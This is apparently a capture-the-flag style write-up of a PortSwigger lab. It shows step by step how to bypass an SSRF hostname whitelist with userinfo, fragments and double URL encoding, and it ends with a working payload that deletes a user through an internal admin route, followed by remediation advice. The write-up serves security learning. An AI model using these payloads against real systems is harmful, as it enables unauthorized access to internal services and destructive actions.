# Lab: SSRF with Whitelist-Based Input Filter

**Difficulty:** Expert  
**Vulnerability:** Server-Side Request Forgery (SSRF)  
**Technique:** URL Parsing Inconsistency, Embedded Userinfo, Fragment Manipulation, Double URL Encoding  
**Status:** Solved

---

## 1. Vulnerability Overview

This lab demonstrates how an attacker can bypass a whitelist-based SSRF protection by exploiting inconsistencies between URL validation and backend URL processing.

The application contains a stock-check functionality that accepts a URL through the `stockApi` parameter. The backend makes an HTTP request to the supplied URL and returns the response.

The developer implemented a hostname whitelist that only allows:

```text
stock.weliketoshop.net
```

Directly accessing internal addresses such as `127.0.0.1` is blocked.

However, the application's URL parsing behavior allows us to manipulate how different processing stages interpret the same URL.

By combining:

- Embedded URL userinfo using `@`.
- URL fragment manipulation using `#`.
- Double URL encoding (`%2523`).
- Different URL parsing and decoding behavior.

We can bypass the hostname validation and make the backend access its own internal admin interface.

**Lab objective:** Access `http://localhost/admin` and delete the user `carlos`.

---

## 2. Source & Sink Identification

### Source

The vulnerable input parameter is:

```http
POST /product/stock
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=2&storeId=1
```

The `stockApi` parameter is user-controlled and accepts a URL.

### Sink

The backend uses the supplied URL to perform an HTTP request.

Conceptually:

```javascript
const stockUrl = request.body.stockApi;

// Validate the URL
// Then make an HTTP request to the supplied destination

const response = await fetch(stockUrl);
```

This is illustrative pseudocode, not the actual application's source code.

### Data Flow

```text
User-controlled stockApi
          |
          v
URL validation
          |
          v
Hostname whitelist check
          |
          v
Backend HTTP request
          |
          v
Internal or external service
          |
          v
Response returned to user
```

The vulnerability exists because URL validation and URL execution do not handle the supplied URL consistently.

---

## 3. Vulnerable Code Analysis

The application appears to extract the hostname from the supplied URL and compare it against the allowed hostname.

The rejection message revealed the validation rule:

```text
External stock check host must be stock.weliketoshop.net
```

This indicates that arbitrary destinations are not accepted.

The important weakness is that URL parsing can involve multiple components or libraries, and they may interpret encoded characters and URL delimiters differently.

### Understanding URL Structure

Consider:

```text
http://username:password@example.com:8080/admin?id=1#section
```

The URL consists of several components:

| Component | Value | Purpose |
|---|---|---|
| Scheme | `http` | Communication protocol |
| Userinfo | `username:password` | Optional user credentials |
| Hostname | `example.com` | Destination server |
| Port | `8080` | Destination service port |
| Path | `/admin` | Requested resource |
| Query | `?id=1` | Additional request parameters |
| Fragment | `#section` | Client-side fragment identifier |

The two important characters in this lab are `@` and `#`.

### A. Understanding Userinfo and `@`

URL userinfo is an optional component located before the hostname.

General syntax:

```text
scheme://userinfo@hostname:port/path
```

Example:

```text
http://username@stock.weliketoshop.net/
```

Breakdown:

```text
http://username@stock.weliketoshop.net/
       |        |
       |        +---- Hostname
       +------------- Userinfo
```

The `@` character separates userinfo from the hostname.

Therefore:

- `username` is interpreted as userinfo.
- `stock.weliketoshop.net` is interpreted as the hostname.

This matters because the whitelist checks the hostname, not simply whether the string contains an unfamiliar username.

As a result, the application accepts a URL containing embedded userinfo while retaining the permitted hostname.

**Important:** Userinfo does not automatically mean that an HTTP Basic Authorization header is sent. It is primarily a URL component used to represent optional user credentials.

### B. Understanding URL Fragments and `#`

The `#` character introduces a URL fragment.

Example:

```text
https://example.com/page#section
```

Here:

- Hostname: `example.com`
- Path: `/page`
- Fragment: `section`

The fragment identifies a location or section within a resource. It is normally not included in the HTTP request sent to the server.

Consider:

```text
http://username#@stock.weliketoshop.net/
```

The first literal `#` changes how the URL is parsed.

The URL is interpreted conceptually as:

```text
http://username
```

with the remaining portion treated as the fragment.

The hostname is no longer the expected:

```text
stock.weliketoshop.net
```

Instead, the parser identifies:

```text
username
```

Consequently, the whitelist validation fails.

This explains why adding a literal `#` causes the application to reject the request.

### C. Understanding Double URL Encoding

The next important concept is encoding.

The character `#` has a special meaning in URLs. We can represent it using percent encoding.

```text
#       = %23
%23     = %2523
```

Therefore:

```text
# → %23 → %2523
```

This is called double URL encoding.

The objective is to make different processing stages interpret the same input differently.

A useful way to understand the encoding layers in this lab:

```text
Raw HTTP form body:

%2523
   |
   | Form URL decoding
   v
%23
   |
   | Subsequent URL processing
   v
#
```

At the validation stage, the encoded character may remain ordinary URL data, allowing the expected hostname to be recognized.

During subsequent URL processing, the encoded delimiter can be interpreted differently.

This creates a URL parsing inconsistency.

**The key weakness is not double encoding by itself. It is the difference between how the validation layer and the HTTP request layer decode and interpret the input.**

---

## 4. Proof of Concept (PoC)

### Step 1: Identify the Stock Check Request

Intercept the stock-check functionality.

Original request parameter:

```http
stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D2%26storeId%3D1
```

Original response:

```http
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8

890
```

This confirms that the backend fetches the supplied URL and returns the stock-check response.

### Step 2: Test Direct Localhost Access

Replace the original URL with:

```text
http://127.0.0.1/
```

Response:

```http
HTTP/1.1 400 Bad Request

"External stock check host must be stock.weliketoshop.net"
```

**Observation:**

The application validates the hostname against a whitelist.

Direct localhost access is rejected.

### Step 3: Test Embedded Userinfo

Try:

```text
http://username@stock.weliketoshop.net/
```

An initial request without the original service port returned:

```http
HTTP/1.1 500 Internal Server Error

Could not connect to external stock check service
```

This was a connectivity failure, not the previous whitelist rejection.

The original stock service used port `8080`, so preserve the original service endpoint:

```text
http://username@stock.weliketoshop.net:8080/product/stock/check?productId=2&storeId=1
```

Response:

```http
HTTP/1.1 200 OK

823
```

**Observation:**

The application accepts the URL containing embedded userinfo.

The hostname remains:

```text
stock.weliketoshop.net
```

This confirms that the URL parser supports the embedded-userinfo syntax.

### Step 4: Test Literal Fragment Manipulation

Append `#` after the username:

```text
http://username#@stock.weliketoshop.net:8080/product/stock/check?productId=2&storeId=1
```

Response:

```http
HTTP/1.1 400 Bad Request

"External stock check host must be stock.weliketoshop.net"
```

**Observation:**

The literal fragment delimiter changes how the hostname is interpreted.

The whitelist no longer recognizes the permitted hostname.

### Step 5: Test Double URL Encoding

Now encode the `#` delimiter twice:

```text
http://username%2523@stock.weliketoshop.net/
```

Form-encoded request body:

```http
stockApi=http%3A%2F%2Fusername%2523%40stock.weliketoshop.net%2F
```

Response:

```http
HTTP/1.1 500 Internal Server Error

Could not connect to external stock check service
```

**Observation:**

The response changed from the explicit whitelist rejection to a backend connection failure.

This is an important clue.

It suggests that the URL passed the initial hostname validation but was interpreted differently during subsequent processing.

PortSwigger identifies this response as suspicious because the backend may be attempting to connect to `username` rather than the approved hostname.

The response alone is not definitive proof of the destination, but it indicates a promising parsing discrepancy.

### Step 6: Access the Internal Admin Interface

Now construct the payload using the internal hostname as the intended destination.

Decoded URL representation:

```text
http://localhost:80%2523@stock.weliketoshop.net/admin
```

Form-encoded request body:

```http
stockApi=http%3A%2F%2Flocalhost%3A80%2523%40stock.weliketoshop.net%2Fadmin
```

Response:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The returned HTML contained:

```html
<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>

<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete</a>
</div>
```

**Verification:**

The internal admin interface is accessible through the SSRF functionality.

This confirms that the whitelist restriction has been bypassed.

### Step 7: Identify the Administrative Action

From the returned HTML, identify the deletion endpoint:

```text
/admin/delete?username=carlos
```

This endpoint accepts the target username as a query parameter.

The next step is to append this path and query string to the SSRF URL.

### Step 8: Final Exploitation

Final URL:

```text
http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

Final form-encoded request body:

```http
stockApi=http%3A%2F%2Flocalhost%3A80%2523%40stock.weliketoshop.net%2Fadmin%2Fdelete%3Fusername%3Dcarlos
```

Response:

```http
HTTP/1.1 302 Found
Location: /admin
Content-Length: 0
```

The application redirected to `/admin` after processing the deletion request.

The PortSwigger lab status changed to:

```text
LAB Solved
```

**Result: The user `carlos` was successfully deleted.**

---

## 5. Payload Breakdown

Final payload:

```text
http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

| Payload component | Purpose |
|---|---|
| `http://` | Specifies the HTTP protocol |
| `localhost` | Intended internal destination |
| `:80` | Internal HTTP service port |
| `%2523` | Double-encoded fragment delimiter |
| `@` | Separates userinfo from hostname |
| `stock.weliketoshop.net` | Whitelisted hostname |
| `/admin/delete` | Internal administrative route |
| `?username=carlos` | Specifies the target account |

### Why Is `@` Important?

It separates userinfo from the hostname.

This allows the URL validation stage to recognize:

```text
stock.weliketoshop.net
```

even though another value is placed before it.

### Why Is `#` Important?

It introduces a URL fragment.

A literal fragment delimiter changes the interpretation of the URL and causes the initial whitelist test to fail.

### Why Is `%2523` Important?

It introduces an encoded delimiter that can be processed differently by separate URL-handling stages.

The objective is to cause a mismatch between URL validation and backend request execution.

### Why Is `/admin` Added After the Whitelisted Hostname?

This is an important part of the exploit.

A hostname only determines which server receives the HTTP request.

The path determines which resource or endpoint is requested.

For example:

```text
http://example.com/
```

requests the root resource.

But:

```text
http://example.com/admin
```

requests the `/admin` resource.

In the exploit, `/admin` is deliberately included after the whitelisted hostname:

```text
http://localhost:80%2523@stock.weliketoshop.net/admin
```

The validation parser can recognize the permitted hostname and the `/admin` path, while subsequent backend URL processing interprets the encoded delimiter differently.

The inconsistent parsing behavior allows the backend to reach the internal admin route.

The exact behavior depends on the application's URL-processing implementation. It should not be assumed that every HTTP client will interpret this payload identically.

### Why Are Both `8080` and `80` Relevant?

The original stock service and the internal admin service are different destinations.

| Service | Hostname | Port |
|---|---|---|
| Original stock service | `stock.weliketoshop.net` | `8080` |
| Internal admin interface | `localhost` | `80` |

The original stock-check URL uses port `8080`.

The target admin interface uses HTTP's default port `80`.

Therefore, the final payload specifies `localhost:80`, not `localhost:8080`.

---

## 6. Attack Flow

```text
1. Capture POST /product/stock
             |
             v
2. Identify stockApi as user-controlled URL
             |
             v
3. Test 127.0.0.1
             |
             v
4. Receive whitelist rejection
             |
             v
5. Test username@stock.weliketoshop.net
             |
             v
6. Confirm embedded userinfo is accepted
             |
             v
7. Introduce literal #
             |
             v
8. Observe hostname validation failure
             |
             v
9. Double URL encode the delimiter
             |
             v
10. Observe backend connection failure
             |
             v
11. Construct localhost:80%2523@stock...
             |
             v
12. Access internal /admin interface
             |
             v
13. Identify /admin/delete?username=carlos
             |
             v
14. Execute the deletion request through SSRF
             |
             v
15. Receive HTTP 302 redirect
             |
             v
          LAB SOLVED
```

---

## 7. Impact

A successful whitelist-based SSRF bypass can allow an attacker to access resources that are intended to remain accessible only from the server or internal network.

Potential impacts depend on the application's internal architecture and the privileges available to the backend.

Examples include:

- Accessing internal administrative interfaces.
- Reading internal-only application resources.
- Accessing services bound to loopback or private network interfaces.
- Interacting with internal APIs and services.
- Performing unauthorized administrative actions when vulnerable endpoints are reachable.
- Accessing sensitive internal information when backend services expose it.

### Impact Demonstrated in This Lab

The demonstrated impact was unauthorized access to the internal admin panel and successful deletion of the `carlos` user.

---

## 8. Remediation

### 1. Use a Consistent URL Parser

Use one reliable URL-parsing implementation for both validation and request execution.

Avoid validating a URL with one parser and fetching it with another parser that may interpret the URL differently.

### 2. Validate the Parsed Hostname

Perform strict hostname validation after parsing the complete URL.

Compare the canonical hostname against an explicit allowlist.

Do not rely on simple substring checks.

### 3. Reject Unnecessary Userinfo

Reject URLs containing unexpected userinfo components.

For example:

```text
http://username@trusted.example/
```

should not be accepted when userinfo is unnecessary for the application.

### 4. Handle Encoded Characters Consistently

Avoid repeated or inconsistent URL decoding.

Validate the final canonical representation that will actually be used for the outbound request.

### 5. Restrict Internal Network Destinations

After DNS resolution, prevent requests to unauthorized destinations, including:

- Loopback addresses.
- Private network ranges.
- Link-local addresses.
- Other restricted internal resources.

Account for DNS rebinding and redirects.

### 6. Validate Redirect Destinations

If the HTTP client follows redirects, validate every redirect destination before following it.

### 7. Apply Network-Level Egress Restrictions

Application-level URL validation should not be the only protection.

Use network firewalls and outbound traffic restrictions to prevent unauthorized access to internal services.

---

## 9. Key Learning Points

1. A hostname whitelist can be bypassed when validation and request execution interpret URLs differently.
2. `@` separates userinfo from the hostname in URL authority syntax.
3. Userinfo is not automatically equivalent to an HTTP Basic Authentication header.
4. `#` introduces a URL fragment and changes how the remaining URL is interpreted.
5. `%2523` represents a double-encoded fragment delimiter.
6. Different URL-processing stages may decode and interpret encoded delimiters differently.
7. HTTP 500 is not necessarily proof of a whitelist rejection; it can indicate a backend connectivity failure.
8. A hostname identifies the destination server, while the path identifies the requested resource.
9. The original stock service port (`8080`) and the internal admin port (`80`) are separate.
10. Always verify the actual impact by accessing the intended internal resource and confirming the resulting action.

---

## 10. Practical Investigation Notes

During real-world testing, use the following workflow:

| Stage | Investigation |
|---|---|
| Input identification | Find parameters that accept URLs |
| Baseline testing | Confirm normal backend fetching |
| Filter identification | Determine whether the application uses a whitelist |
| Parser testing | Investigate userinfo, fragments and hostname parsing |
| Encoding testing | Test single and multiple decoding behavior |
| Connectivity testing | Distinguish validation errors from connection failures |
| Internal enumeration | Identify accessible internal services and routes |
| Impact verification | Confirm what data or actions are actually accessible |

**Important:** Do not treat an HTTP 500 response or a successful URL validation as sufficient evidence of exploitable SSRF. Verify the actual destination and demonstrate the impact safely.

---

## References

- [PortSwigger Web Security Academy — SSRF with whitelist-based input filter](https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter)
- [PortSwigger — Server-side request forgery (SSRF)](https://portswigger.net/web-security/ssrf)

